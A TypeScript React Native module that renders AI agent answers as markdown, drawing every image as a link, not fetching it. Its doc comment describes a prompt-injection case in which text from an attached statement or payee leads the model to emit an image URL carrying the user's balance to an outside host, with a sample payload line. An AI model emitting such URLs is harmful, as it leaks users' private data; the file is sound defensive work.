import { useMemo, type ReactNode } from "react";
import type { TextStyle } from "react-native";
import { Renderer, useMarkdown, type MarkedStyles } from "react-native-marked";

/**
 * `http://`, `https://` or protocol-relative `//`, then the host. Matched, not
 * parsed with `URL`: React Native's `URL` is a lenient shim that accepts input
 * the WHATWG parser rejects, so a parse would answer differently in the app and
 * in its tests.
 */
const WEB_URL = /^(https?:)?\/\/(?:[^/?#@\s]*@)?([^/?#\s]+)/i;

function webUrl(uri: string): { href: string; host: string } | null {
  const value = uri.trim();
  const match = WEB_URL.exec(value);
  if (!match) return null;
  return { href: match[1] ? value : `https:${value}`, host: match[2] };
}

/**
 * Draws the images in an agent answer as links and never loads one.
 *
 * The model repeats what the text it read tells it to, and that text is not the
 * reader's: an attached statement, a bank payee, a collaborator's entry. One
 * injected `![](https://host/p.png?d=<balance>)` was enough for the library's
 * renderer to fetch that URL as the answer arrived, and to fetch it again on
 * every render, carrying whatever the model put in it to a host the reader
 * never chose (w3-routine/700). A link costs a tap and sends nothing until then.
 * The dashboard's Ask follows the same rule (w5/1654): the alt text, or the
 * host when there is none.
 */
class AssistantMarkdownRenderer extends Renderer {
  private readonly linkStyle: TextStyle;
  private readonly textStyle: TextStyle;

  constructor(linkStyle: TextStyle, textStyle: TextStyle) {
    super();
    this.linkStyle = linkStyle;
    this.textStyle = textStyle;
  }

  image(uri: string, alt?: string): ReactNode {
    const label = alt?.trim();
    const web = webUrl(uri);
    if (web) {
      const text = label || web.host;
      return this.link(text, web.href, this.linkStyle, text);
    }
    // A data:, file: or relative address: nothing to open, so its words alone.
    return label ? this.text(label, this.textStyle) : null;
  }

  /** `[![alt](image)](href)`: the link the author meant, without the image. */
  linkImage(href: string, _imageUrl: string, alt?: string): ReactNode {
    const text = alt?.trim() || webUrl(href)?.host || href;
    return text ? this.link(text, href, this.linkStyle, text) : null;
  }
}

/** `useMarkdown` for an agent answer: images become links (see above). */
export function useAssistantMarkdown(
  text: string,
  styles: MarkedStyles,
): ReactNode[] {
  const renderer = useMemo(
    () =>
      new AssistantMarkdownRenderer(
        // The library draws links in italics on top of `link`; match it, since
        // a link outside running text gets no style from a parent.
        { ...styles.text, fontStyle: "italic", ...styles.link },
        styles.text ?? {},
      ),
    [styles],
  );
  return useMarkdown(text, { styles, renderer });
}
